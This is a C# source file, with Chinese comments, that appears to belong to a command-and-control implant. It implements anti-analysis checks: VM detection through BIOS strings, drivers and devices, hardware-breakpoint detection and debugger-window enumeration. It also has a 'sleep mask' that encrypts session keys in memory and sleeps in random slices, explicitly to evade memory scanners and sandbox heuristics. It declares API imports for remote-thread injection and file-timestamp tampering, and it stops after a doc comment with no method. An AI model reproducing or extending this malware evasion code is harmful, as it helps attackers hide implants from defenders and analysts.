// YjEvasionDeep.cs，对抗层第二批：深度反分析 / 持久化 / 痕迹清理 / 注入
//
// 与 YjEvasion.cs 的分工
//   YjEvasion.cs  = 启动期门禁 + 内存补丁（AMSI/ETW/ntdll hook）+ 基础环境检测
//   YjEvasionDeep.cs = 操作员主动调用的对抗手段：更硬的检测、更深的隐藏、
//                   痕迹清除、后门式持久化、跨进程注入
//
// 设计原则
//   * 需要管理员权限的动作先判 IsElv()，不给就明确报错。静默失败比报错更难排查。
//   * 写注册表 / 写磁盘的动作都提供 action=del 反向操作，避免无法收拾现场。
//   * 敏感字符串沿用 XOR+base64（S_* 常量在 YjEvasion.cs 里，本文件复用 Dec/Sp）。
//   * 语言限制：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static partial class EvasionDeep
    {
        // ============================================================ 助手 ==
        static void Xq(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static void Xr(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 3);
        }

        static string Xs(Dictionary<string, object> a, string k, string d)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return d;
        }

        static int Xt(Dictionary<string, object> a, string k, int d)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return d; }
            }
            return d;
        }

        static string Xu(string b64) { return Evasion.Dec(b64); }
        static string[] Xv(string b64) { return Evasion.Sp(b64); }

        // ======================================================= P/Invoke ==
        [DllImport("kernel32")]
        static extern IntPtr GetCurrentThread();

        [DllImport("kernel32")]
        static extern bool GetThreadContext(IntPtr hThread, IntPtr ctx);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr OpenThread(uint access, bool inherit, int tid);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr VirtualAllocEx(IntPtr proc, IntPtr addr, UIntPtr size,
                                            uint allocType, uint protect);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool VirtualFreeEx(IntPtr proc, IntPtr addr, UIntPtr size, uint freeType);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool WriteProcessMemory(IntPtr proc, IntPtr addr, byte[] buf,
                                              UIntPtr size, out UIntPtr written);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
        static extern IntPtr GetProcAddress(IntPtr mod, string name);

        [DllImport("kernel32", CharSet = CharSet.Ansi)]
        static extern IntPtr GetModuleHandleA(string name);

        [DllImport("kernel32", SetLastError = true)]
        static extern IntPtr CreateRemoteThread(IntPtr proc, IntPtr sa, UIntPtr stackSize,
                                                IntPtr startAddr, IntPtr param,
                                                uint flags, out uint tid);

        [DllImport("kernel32")]
        static extern uint WaitForSingleObject(IntPtr h, uint ms);

        [DllImport("kernel32")]
        static extern bool GetExitCodeThread(IntPtr h, out uint code);

        [DllImport("user32")]
        static extern bool EnumWindows(EnumProc cb, IntPtr p);

        delegate bool EnumProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32", CharSet = CharSet.Unicode)]
        static extern int GetClassNameW(IntPtr hWnd, StringBuilder buf, int max);

        [DllImport("user32", CharSet = CharSet.Unicode)]
        static extern int GetWindowTextW(IntPtr hWnd, StringBuilder buf, int max);

        [DllImport("user32")]
        static extern bool IsWindowVisible(IntPtr hWnd);

        [DllImport("advapi32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcessW(string app, string cmd,
                                          IntPtr pa, IntPtr ta, bool inherit, uint flags,
                                          IntPtr env, string cwd,
                                          ref SIEX si, out PI pi);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool InitializeProcThreadAttributeList(IntPtr list, int count,
                                                             int flags, ref IntPtr size);

        [DllImport("kernel32", SetLastError = true)]
        static extern bool UpdateProcThreadAttribute(IntPtr list, uint flags, IntPtr attr,
                                                     ref IntPtr val, UIntPtr size,
                                                     IntPtr prev, IntPtr retSize);

        [DllImport("kernel32")]
        static extern void DeleteProcThreadAttributeList(IntPtr list);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec,
                                         uint disp, uint flags, IntPtr tmpl);

        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool SetFileTime(IntPtr h, ref long create, ref long access,
                                       ref long write);

        [DllImport("advapi32", SetLastError = true)]
        static extern int SystemFunction040(byte[] mem, uint size, uint flags);

        [DllImport("advapi32", SetLastError = true)]
        static extern int SystemFunction041(byte[] mem, uint size, uint flags);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct SI
        {
            public int cb;
            public IntPtr lpReserved;
            public IntPtr lpDesktop;
            public IntPtr lpTitle;
            public int dwX, dwY, dwXSize, dwYSize;
            public int dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
            public short wShowWindow, cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct SIEX
        {
            public SI StartupInfo;
            public IntPtr lpAttributeList;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PI
        {
            public IntPtr hProcess, hThread;
            public int dwProcessId, dwThreadId;
        }

        // ============================================== 深度反分析检测 ==
        /// <summary>
        /// hypervisor 综合判定。
        /// 托管代码拿不到 CPUID 指令，所以走三条硬件级旁路：
        ///   ① 注册表 HARDWARE\DESCRIPTION\System\BIOS 的厂商串（固件级，非软件可改）
        ///   ② 已安装的虚拟化内核驱动服务（装了才能跑，卸载会掉功能）
        ///   ③ 设备对象 \\.\vmci 等（只有 Guest Additions 才注册）
        /// 三者任一命中即判定为虚拟环境。
        /// </summary>
        public static string X1()
        {
            var hits = new List<string>();

            // ① BIOS 固件串
            try
            {
                using (var k = Registry.LocalMachine.OpenSubKey(
                    @"HARDWARE\DESCRIPTION\System\BIOS"))
                {
                    if (k != null)
                    {
                        string[] fields = { "SystemManufacturer", "SystemProductName",
                                            "BIOSVendor", "BaseBoardManufacturer" };
                        foreach (string f in fields)
                        {
                            string v = k.GetValue(f) as string;
                            if (string.IsNullOrEmpty(v)) continue;
                            string lv = v.ToLowerInvariant();
                            foreach (string tag in Evasion.Sp(Evasion.K19))
                            {
                                if (tag.Length < 3) continue;
                                if (lv.IndexOf(tag) >= 0)
                                {
                                    string line = f + "=" + v.Trim();
                                    if (!hits.Contains(line)) hits.Add(line);
                                    break;
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception) { }

            // ② + ③ 驱动服务与设备对象
            try
            {
                string vd = X4();
                if (vd != null) hits.Add(vd);
            }
            catch (Exception) { }

            return hits.Count == 0 ? null : string.Join("; ", hits.ToArray());
        }

        /// <summary>
        /// 硬件断点检测：调试器常用 DR0~DR3 下硬件执行断点，不修改代码字节，
        /// 因此软件校验和扫描查不出来。直接读线程上下文里的调试寄存器。
        /// x64 CONTEXT 偏移固定：0x48=Dr0 0x50=Dr1 0x58=Dr2 0x60=Dr3 0x70=Dr7。
        /// </summary>
        public static string X2()
        {
            try
            {
                var buf = new byte[1232];           // sizeof(CONTEXT) on x64
                // ContextFlags: CONTEXT_AMD64(0x00100000) | CONTEXT_DEBUG_REGISTERS(0x00000010)
                BitConverter.GetBytes(0x00100010).CopyTo(buf, 0x30);

                var h = GCHandle.Alloc(buf, GCHandleType.Pinned);
                bool ok;
                try { ok = GetThreadContext(GetCurrentThread(), h.AddrOfPinnedObject()); }
                finally { h.Free(); }
                if (!ok) return null;

                long dr0 = BitConverter.ToInt64(buf, 0x48);
                long dr1 = BitConverter.ToInt64(buf, 0x50);
                long dr2 = BitConverter.ToInt64(buf, 0x58);
                long dr3 = BitConverter.ToInt64(buf, 0x60);
                long dr7 = BitConverter.ToInt64(buf, 0x70);

                var hits = new List<string>();
                if (dr0 != 0) hits.Add("DR0=0x" + dr0.ToString("X"));
                if (dr1 != 0) hits.Add("DR1=0x" + dr1.ToString("X"));
                if (dr2 != 0) hits.Add("DR2=0x" + dr2.ToString("X"));
                if (dr3 != 0) hits.Add("DR3=0x" + dr3.ToString("X"));
                // DR7 的低 8 位是 L0-G3 使能位，非零说明断点处于激活状态
                if ((dr7 & 0xFF) != 0 && hits.Count == 0) hits.Add("DR7 使能位=0x" + (dr7 & 0xFF).ToString("X"));
                return hits.Count == 0 ? null : "硬件断点: " + string.Join(", ", hits.ToArray());
            }
            catch (Exception) { return null; }
        }

        /// <summary>
        /// 调试器窗口枚举。OllyDbg/x64dbg/WinDbg 都会创建特征窗口类名，
        /// 即使进程名被改过，窗口类名也改不掉。
        /// </summary>
        public static string X3()
        {
            var hits = new List<string>();
            try
            {
                var bad = Xv(Evasion.K25);
                EnumWindows(delegate (IntPtr h, IntPtr p)
                {
                    try
                    {
                        if (!IsWindowVisible(h)) return true;
                        var cls = new StringBuilder(256);
                        GetClassNameW(h, cls, 256);
                        string c = cls.ToString();
                        if (c.Length == 0) return true;
                        string lc = c.ToLowerInvariant();
                        foreach (string b in bad)
                        {
                            if (b.Length < 3) continue;
                            if (lc.IndexOf(b) >= 0)
                            {
                                var t = new StringBuilder(256);
                                GetWindowTextW(h, t, 256);
                                string tag = c + (t.Length > 0 ? " [" + t.ToString() + "]" : "");
                                if (!hits.Contains(tag)) hits.Add(tag);
                                break;
                            }
                        }
                    }
                    catch (Exception) { }
                    return true;
                }, IntPtr.Zero);
            }
            catch (Exception) { }
            return hits.Count == 0 ? null : "调试器窗口: " + string.Join(", ", hits.ToArray());
        }

        /// <summary>
        /// 虚拟化设备与驱动检测：\\.\vmci 等设备对象只有客户机装了
        /// VMware Tools / VBox Guest Additions 才存在；驱动服务同理。
        /// 这层比注册表 BIOS 串更难伪造，因为要真装驱动。
        /// </summary>
        public static string X4()
        {
            var hits = new List<string>();
            try
            {
                foreach (string dev in Xv(Evasion.K30))
                {
                    if (dev.Length == 0) continue;
                    IntPtr h = IntPtr.Zero;
                    try
                    {
                        // GENERIC_READ=0x80000000, FILE_SHARE_RW=3, OPEN_EXISTING=3
                        h = CreateFileW(dev, 0x80000000, 3, IntPtr.Zero, 3, 0, IntPtr.Zero);
                        if (h != IntPtr.Zero && h != (IntPtr)(-1))
                            hits.Add("设备 " + dev);
                    }
                    catch (Exception) { }
                    finally
                    {
                        try { if (h != IntPtr.Zero && h != (IntPtr)(-1)) CloseHandle(h); }
                        catch (Exception) { }
                    }
                }
            }
            catch (Exception) { }

            try
            {
                using (var k = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Services"))
                {
                    if (k != null)
                    {
                        foreach (string name in k.GetSubKeyNames())
                        {
                            string ln = name.ToLowerInvariant();
                            foreach (string s in Xv(Evasion.K23))
                            {
                                if (s.Length == 0) continue;
                                if (ln == s || ln.StartsWith(s))
                                {
                                    string tag = "服务 " + name;
                                    if (!hits.Contains(tag)) hits.Add(tag);
                                    break;
                                }
                            }
                        }
                    }
                }
            }
            catch (Exception) { }
            return hits.Count == 0 ? null : string.Join("; ", hits.ToArray());
        }

        /// <summary>第二批检测的聚合入口，供启动期与手动自检共用。</summary>
        public static List<string> X5()
        {
            var hits = new List<string>();
            try { string s = X2(); if (s != null) hits.Add(s); } catch (Exception) { }
            try { string s = X3(); if (s != null) hits.Add(s); } catch (Exception) { }
            try { string s = X4(); if (s != null) hits.Add("虚拟化: " + s); } catch (Exception) { }
            return hits;
        }

        // ================================================ sleep mask ==
        // 敏感内存区登记表：启动时把 PSK / build token 的副本登记进来，
        // 休眠前用 RtlEncryptMemory 就地加密，醒来还原。
        // 内存扫描（BeaconEye / Hunt-Sleeping-Beacons）看到的就是一堆密文。
        static readonly List<byte[]> _sec = new List<byte[]>();
        static readonly object _secLock = new object();

        // 本次掩码窗口内真正被加密成功的那些块。
        //
        // 不能直接用 _sec 去解密：_sec 是长期登记表，会跨越掩码窗口增长。
        // Xl 的加密窗口（Xo(true)）与解密窗口（finally 里的 Xo(false)）之间
        // 隔着整个休眠期，这段时间里 YjAgent.cs 的重连路径仍会调 Xp() 往 _sec
        // 追加新 Channel 的 TxKey/RxKey，它们是明文。醒来时无差别遍历 _sec
        // 解密，就会对这两块明文调用 SystemFunction041（把明文当密文解），新
        // 会话密钥被写成垃圾，之后所有 Seal/Open 全部失败，会话永久失联且没有
        // 任何日志。
        //
        // 修法：加密成功才登记进 _enc，解密只认 _enc。窗口外追加的明文不在
        // _enc 里，不会被误伤。
        static readonly List<byte[]> _enc = new List<byte[]>();

        // 掩码期间收发必须让路：否则 Channel.Seal/Open 会拿密文当密钥用，
        // 结果就是解出乱码 → 连接被判定损坏 → 掉线。
        // 收发两侧都先拿这把锁，掩码持锁整个休眠期。
        public static readonly object Xz = new object();

        /// <summary>
        /// 登记一块敏感内存。存的是原始数组引用，必须就地加密才有意义。
        /// 复制一份去加密等于什么都没做（真密钥还在原处明文躺着）。
        /// 调用方必须保证该数组长度是 8 的倍数（AES-256 密钥正好 32 字节）。
        /// </summary>
        public static void Xm(byte[] data)
        {
            if (data == null || data.Length < 8) return;
            if (data.Length > 256) return;          // RtlEncryptMemory 上限
            if (data.Length % 8 != 0) return;       // 长度必须 8 对齐
            lock (_secLock)
            {
                foreach (var b in _sec) if (ReferenceEquals(b, data)) return;
                // 硬上限：_sec 只增不删会让长跑会话在反复断线重连后无限增长
                // （每次重连都登记新 Channel 的 TxKey/RxKey，旧连接的密钥数组
                // 被永久强引用，既不能被 GC 也仍参与每轮 mask 的加解密）。每次
                // mask 都要对几十上百块已废弃密钥做 SystemFunction040/041，
                // 静默期 CPU 与耗时线性上升，内存只涨不降。正常运行最多同时
                // 存在 2~3 个 Channel，32 已远超需要。
                if (_sec.Count >= 32) _sec.RemoveAt(0);
                _sec.Add(data);
            }
        }

        /// <summary>
        /// 注销一批已废弃的敏感内存（Transport 关闭时调用）。
        ///
        /// 「满 32 就淘汰最老一条」只能兜底，真正的清理应该在传输层关闭时主动
        /// 做，否则旧密钥会一直占着名额，把当前活跃 Channel 的密钥挤出登记表，
        /// 掩码时就漏掉了真正该保护的那几块。
        /// </summary>
        public static void Xd(byte[][] dead)
        {
            if (dead == null || dead.Length == 0) return;
            lock (_secLock)
            {
                for (int i = _sec.Count - 1; i >= 0; i--)
                {
                    foreach (var d in dead)
                        if (d != null && ReferenceEquals(_sec[i], d)) { _sec.RemoveAt(i); break; }
                }
            }
        }

        /// <summary>取回第一块登记的内存（用于还原 PSK 等）。</summary>
        public static byte[] Xn(int idx)
        {
            // 注意：掩码窗口内取到的是密文。当前全仓库无调用点，
            // 保留仅为调试用途，新增调用点前必须先判断是否处于窗口内。
            lock (_secLock)
            {
                if (idx < 0 || idx >= _sec.Count) return null;
                var c = new byte[_sec[idx].Length];
                Buffer.BlockCopy(_sec[idx], 0, c, 0, c.Length);
                return c;
            }
        }

        static int Xo(bool enc)
        {
            int ok = 0;
            lock (_secLock)
            {
                // 加密方向：遍历全表，成功的块登记进 _enc
                if (enc)
                {
                    _enc.Clear();
                    foreach (var b in _sec)
                    {
                        try
                        {
                            // RTL_ENCRYPT_OPTION_SAME_PROCESS = 0
                            int st = SystemFunction040(b, (uint)b.Length, 0);
                            if (st >= 0) { _enc.Add(b); ok++; }
                        }
                        catch (Exception) { }
                    }
                    return ok;
                }

                // 解密方向：只遍历 _enc，绝不动窗口外新追加的明文
                foreach (var b in _enc)
                {
                    try
                    {
                        int st = SystemFunction041(b, (uint)b.Length, 0);
                        if (st >= 0) ok++;
                    }
                    catch (Exception) { }
                }
                _enc.Clear();
            }
            return ok;
        }

        /// <summary>
        /// 静默休眠：加密登记过的敏感内存 → 长时间无网络无 CPU →
        /// 醒来解密。期间进程仍在线，但内存里搜不到任何密钥。
        /// </summary>
        public static string Xl(int seconds)
        {
            if (seconds < 1) seconds = 1;
            var sw = Stopwatch.StartNew();
            int n = 0;
            // 掩码期间整条连接是合法的静默：收发两侧都被 Xz 挡住，一帧都发不
            // 出去。心跳看门狗必须知道这件事，否则会把「正在做 sleep mask」误判
            // 成「主循环卡死」并强制断链重连，而重连要拿 Xz 加密新 Channel 的
            // 握手包，一样会卡住，结果是掩码没做完、连接也废了。
            //
            // 用「结束时刻」而不是布尔标志：即使 Xl 内部抛异常提前退出，finally
            // 里也会把 MaskUntil 归零，不会留下一个永远为真的标志。
            MaskUntil = unchecked(Environment.TickCount + (seconds + 30) * 1000);
            lock (Xz)
            {
                // 持锁整段休眠：收发线程会阻塞在锁上，等醒来再继续，
                // 因此不会拿密文当密钥用。
                n = Xo(true);
                try
                {
                    // 分片睡，避免被沙箱的「超长 Sleep 即恶意」启发式命中
                    int left = seconds;
                    var r = new Random();
                    while (left > 0)
                    {
                        int step = Math.Min(left, r.Next(20, 45));
                        Thread.Sleep(step * 1000);
                        left -= step;
                    }
                }
                finally
                {
                    Xo(false);
                    MaskUntil = 0;
                }
            }
            sw.Stop();
            return "sleep mask 完成：加密 " + n + " 块敏感内存，静默 " +
                   (sw.ElapsedMilliseconds / 1000) + " 秒后已还原";
        }

        /// <summary>sleep mask 预计结束时刻（Environment.TickCount）。0 表示未在掩码中。</summary>
        public static volatile int MaskUntil = 0;


        /// <summary>启动期：把关键密钥登记进 sleep mask 保护范围。</summary>
    }
}
